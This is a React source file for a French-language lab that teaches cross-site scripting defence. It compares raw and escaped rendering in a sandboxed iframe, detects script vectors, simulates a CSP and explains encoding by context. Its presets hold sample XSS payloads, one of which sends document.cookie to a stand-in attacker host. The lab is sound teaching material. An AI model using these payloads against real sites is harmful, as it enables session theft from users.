import { useMemo, useState } from 'react';
import { Icon } from '../components/Icon';
import './xss.css';

const presets: { label: string; value: string }[] = [
  { label: 'Mise en forme', value: '<b>gras</b>' },
  { label: 'img onerror', value: '<img src=x onerror=alert(document.cookie)>' },
  { label: 'script inline', value: '<script>alert(1)</script>' },
  { label: 'URL javascript:', value: '<a href="javascript:alert(1)">clic</a>' },
  { label: 'svg + exfiltration', value: "<svg onload=fetch('//attaquant.example/?c='+document.cookie)>" },
  { label: 'script de même origine', value: '<script src="/uploads/avatar.js"></script>' },
];

type VectorKind = 'inline' | 'external' | 'handler' | 'jsurl';

interface Vector {
  kind: VectorKind;
  code: string;
  trigger: string;
  cspBlocked: boolean;
  cspReason: string;
}

function detect(html: string): Vector[] {
  const out: Vector[] = [];
  for (const m of html.matchAll(/<script\b([^>]*)>([\s\S]*?)(?:<\/script\s*>|$)/gi)) {
    const src = m[1].match(/\bsrc\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))/i);
    if (src) {
      const url = src[1] ?? src[2] ?? src[3] ?? '';
      const external = /^([a-z][a-z0-9+.-]*:)?\/\//i.test(url) || /^[a-z][a-z0-9+.-]*:/i.test(url);
      out.push({
        kind: 'external',
        code: url,
        trigger: 'au chargement de la page',
        cspBlocked: external,
        cspReason: external
          ? 'origine externe absente de script-src'
          : 'autorisé : le fichier provient de la même origine. Si un utilisateur peut téléverser un fichier sur le site, \'self\' ne protège plus.',
      });
    } else if (m[2].trim()) {
      out.push({
        kind: 'inline',
        code: m[2].trim(),
        trigger: 'au chargement de la page',
        cspBlocked: true,
        cspReason: 'script inline sans nonce ni hash',
      });
    }
  }
  for (const m of html.matchAll(/<[a-z][^>]*?[\s/](on[a-z]+)\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))/gi)) {
    const ev = m[1].toLowerCase();
    out.push({
      kind: 'handler',
      code: m[2] ?? m[3] ?? m[4] ?? '',
      trigger: ['onerror', 'onload'].includes(ev) ? `automatiquement (${ev})` : `à l'interaction (${ev})`,
      cspBlocked: true,
      cspReason: 'gestionnaire d\'événement inline',
    });
  }
  for (const m of html.matchAll(/\b(?:href|src|action|formaction)\s*=\s*(?:"\s*javascript:([^"]*)"|'\s*javascript:([^']*)'|javascript:([^\s>]*))/gi)) {
    out.push({
      kind: 'jsurl',
      code: m[1] ?? m[2] ?? m[3] ?? '',
      trigger: 'au clic',
      cspBlocked: true,
      cspReason: 'URL javascript: considérée comme du script inline',
    });
  }
  return out;
}

const escapeHtml = (s: string) =>
  s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;');

type Ctx = 'html' | 'attr' | 'js' | 'url';

const contexts: Record<
  Ctx,
  { label: string; template: string; payload: string; verdict: 'Sûr' | 'Inadapté' | 'Insuffisant'; tag: string; explain: string }
> = {
  html: {
    label: 'Corps HTML',
    template: '<p class="comment">{x}</p>',
    payload: '<img src=x onerror=alert(1)>',
    verdict: 'Sûr',
    tag: 'tag-good',
    explain:
      'L\'encodage des entités HTML neutralise < et > : aucune balise ne peut naître. React, Vue, Twig ou Jinja2 le font par défaut ; les échappatoires (dangerouslySetInnerHTML, v-html, |safe) réintroduisent le risque.',
  },
  attr: {
    label: 'Attribut',
    template: '<input name="pseudo" value="{x}">',
    payload: '" autofocus onfocus="alert(1)',
    verdict: 'Sûr',
    tag: 'tag-good',
    explain:
      'Le guillemet ferme l\'attribut et en ouvre un nouveau. L\'encodage doit inclure " et \', et l\'attribut doit toujours être entre guillemets : sans guillemets, un simple espace suffit à injecter un attribut.',
  },
  js: {
    label: 'JavaScript',
    template: "<script>const pseudo = '{x}';</script>",
    payload: "';alert(1);//",
    verdict: 'Inadapté',
    tag: 'tag-warn',
    explain:
      'Dans un <script>, les entités HTML ne sont pas décodées : la donnée est corrompue, et la séquence </script> casse le bloc quel que soit l\'échappement JavaScript. Ne générez pas de code : placez la donnée en JSON dans un attribut data-* ou un <script type="application/json">, puis lisez-la avec JSON.parse.',
  },
  url: {
    label: 'URL',
    template: '<a href="{x}">Mon site</a>',
    payload: 'javascript:alert(document.cookie)',
    verdict: 'Insuffisant',
    tag: 'tag-bad',
    explain:
      'javascript:alert(…) ne contient aucun caractère spécial HTML : l\'encodage le laisse intact et le lien s\'exécute au clic. Il faut valider le schéma par liste blanche (http:, https:) après analyse avec new URL(), puis encoder l\'attribut. Pour un paramètre de requête, utilisez encodeURIComponent().',
  },
};

const frameDoc = (body: string) =>
  `<!doctype html><html><head><meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'"><style>body{margin:0;padding:10px 12px;font:14px/1.5 system-ui,sans-serif;color:#e7edf6;background:#0b0f18;word-break:break-word}a{color:#67e8f9}.m{color:#7d8ba1;font-size:12px;margin-bottom:4px}</style></head><body><div class="m">Commentaire publié par un visiteur</div><div>${body}</div></body></html>`;

export default function XssLab() {
  const [input, setInput] = useState('<img src=x onerror=alert(document.cookie)>');
  const [csp, setCsp] = useState(false);
  const [ctx, setCtx] = useState<Ctx>('html');

  const vectors = useMemo(() => detect(input), [input]);
  const srcDoc = useMemo(() => frameDoc(input), [input]);
  const c = contexts[ctx];
  const executed = vectors.filter((v) => !(csp && v.cspBlocked));

  return (
    <div className="lab xss">
      <label className="field">
        Commentaire envoyé au serveur
        <textarea className="textarea xss-input" value={input} onChange={(e) => setInput(e.target.value)} spellCheck={false} />
      </label>
      <div className="lab-row xss-presets">
        {presets.map((p) => (
          <button key={p.label} className={`btn ${p.value === input ? 'active' : ''}`} onClick={() => setInput(p.value)} title={p.value}>
            {p.label}
          </button>
        ))}
      </div>

      <div className="lab-grid2">
        <section className="xss-pane bad">
          <header>
            <span className="tag tag-bad">A</span> Rendu non échappé
          </header>
          <p className="muted small">Le serveur insère le commentaire tel quel dans la page.</p>
          <iframe className="xss-frame" sandbox="" srcDoc={srcDoc} title="Rendu non échappé, scripts désactivés" />
          <div className="xss-verdicts" role="status">
            {vectors.length === 0 && (
              <p className="xss-v neutral">
                <Icon name="info" size={14} /> Aucun vecteur d'exécution détecté. Le HTML reste interprété : une injection de
                balises suffit déjà à afficher un faux formulaire ou un faux message.
              </p>
            )}
            {vectors.map((v, i) =>
              csp && v.cspBlocked ? (
                <p key={i} className="xss-v blocked">
                  <Icon name="shield" size={14} />
                  <span>
                    Bloqué par la CSP : <span className="mono">{v.code}</span> <span className="muted">({v.cspReason})</span>
                  </span>
                </p>
              ) : (
                <p key={i} className="xss-v exec">
                  <Icon name="alert" size={14} />
                  <span>
                    Le navigateur {v.kind === 'external' ? 'chargerait et exécuterait' : 'exécuterait'}, {v.trigger} :{' '}
                    <span className="mono">{v.code}</span>
                    {csp && <span className="muted"> ({v.cspReason})</span>}
                  </span>
                </p>
              ),
            )}
          </div>
          <p className="muted small xss-safe">
            Aperçu isolé dans une iframe sandbox sans allow-scripts : rien ne s'exécute réellement.
          </p>
        </section>

        <section className="xss-pane good">
          <header>
            <span className="tag tag-good">B</span> Rendu échappé
          </header>
          <p className="muted small">Le commentaire est encodé avant insertion : il s'affiche comme du texte.</p>
          <div className="xss-escaped">{input}</div>
          <div className="field">
            HTML réellement envoyé
            <pre className="console">{escapeHtml(input)}</pre>
          </div>
          <p className="xss-v ok">
            <Icon name="check" size={14} /> Aucune balise interprétée, aucun script exécutable.
          </p>
        </section>
      </div>

      <section className="xss-pane">
        <header>
          <span className="tag tag-info">C</span> Content Security Policy
          <label className="toggle xss-toggle">
            <input type="checkbox" checked={csp} onChange={(e) => setCsp(e.target.checked)} />
            Activer sur le rendu A
          </label>
        </header>
        <pre className="console">Content-Security-Policy: script-src 'self'</pre>
        <p className="small xss-text">
          Sans <span className="mono">'unsafe-inline'</span>, le navigateur refuse tout JavaScript écrit dans la page : balises{' '}
          <span className="mono">&lt;script&gt;</span> inline, attributs <span className="mono">on*</span> et URL{' '}
          <span className="mono">javascript:</span>. Seuls les fichiers servis par l'origine s'exécutent.{' '}
          {csp && vectors.length > 0 && (
            <strong>
              {executed.length === 0
                ? 'Ici, tous les vecteurs détectés sont bloqués.'
                : `Ici, ${executed.length} vecteur${executed.length > 1 ? 's passent' : ' passe'} malgré la CSP.`}
            </strong>
          )}
        </p>
        <p className="lab-note">
          <strong>Défense en profondeur, pas remède.</strong> La CSP limite l'impact d'un encodage oublié, mais ne le remplace
          pas : une politique trop large (<span className="mono">'unsafe-inline'</span>, CDN publics, fichiers téléversables sur
          l'origine) se contourne, et l'injection HTML sans script reste possible. Visez une CSP stricte à base de nonce :{' '}
          <span className="mono">script-src 'nonce-…' 'strict-dynamic'; object-src 'none'; base-uri 'none'</span>.
        </p>
      </section>

      <section className="xss-pane">
        <header>
          <Icon name="layers" size={16} /> Le contexte d'insertion change l'encodage
        </header>
        <div className="seg xss-seg" role="group" aria-label="Contexte d'insertion">
          {(Object.keys(contexts) as Ctx[]).map((k) => (
            <button key={k} className={ctx === k ? 'active' : ''} onClick={() => setCtx(k)}>
              {contexts[k].label}
            </button>
          ))}
        </div>
        <div className="lab-grid2">
          <div className="field">
            Gabarit côté serveur
            <pre className="console">{c.template}</pre>
          </div>
          <div className="field">
            Charge utile typique
            <div className="xss-payload">
              <pre className="console">{c.payload}</pre>
              <button className="btn" onClick={() => setInput(c.payload)}>
                Utiliser
              </button>
            </div>
          </div>
          <div className="field">
            Insertion brute de votre saisie
            <pre className="console xss-raw">{c.template.replace('{x}', () => input)}</pre>
          </div>
          <div className="field">
            <span>
              Avec encodage HTML <span className={`tag ${c.tag}`}>{c.verdict}</span>
            </span>
            <pre className="console">{c.template.replace('{x}', () => escapeHtml(input))}</pre>
          </div>
        </div>
        <p className="lab-note">{c.explain}</p>
      </section>
    </div>
  );
}
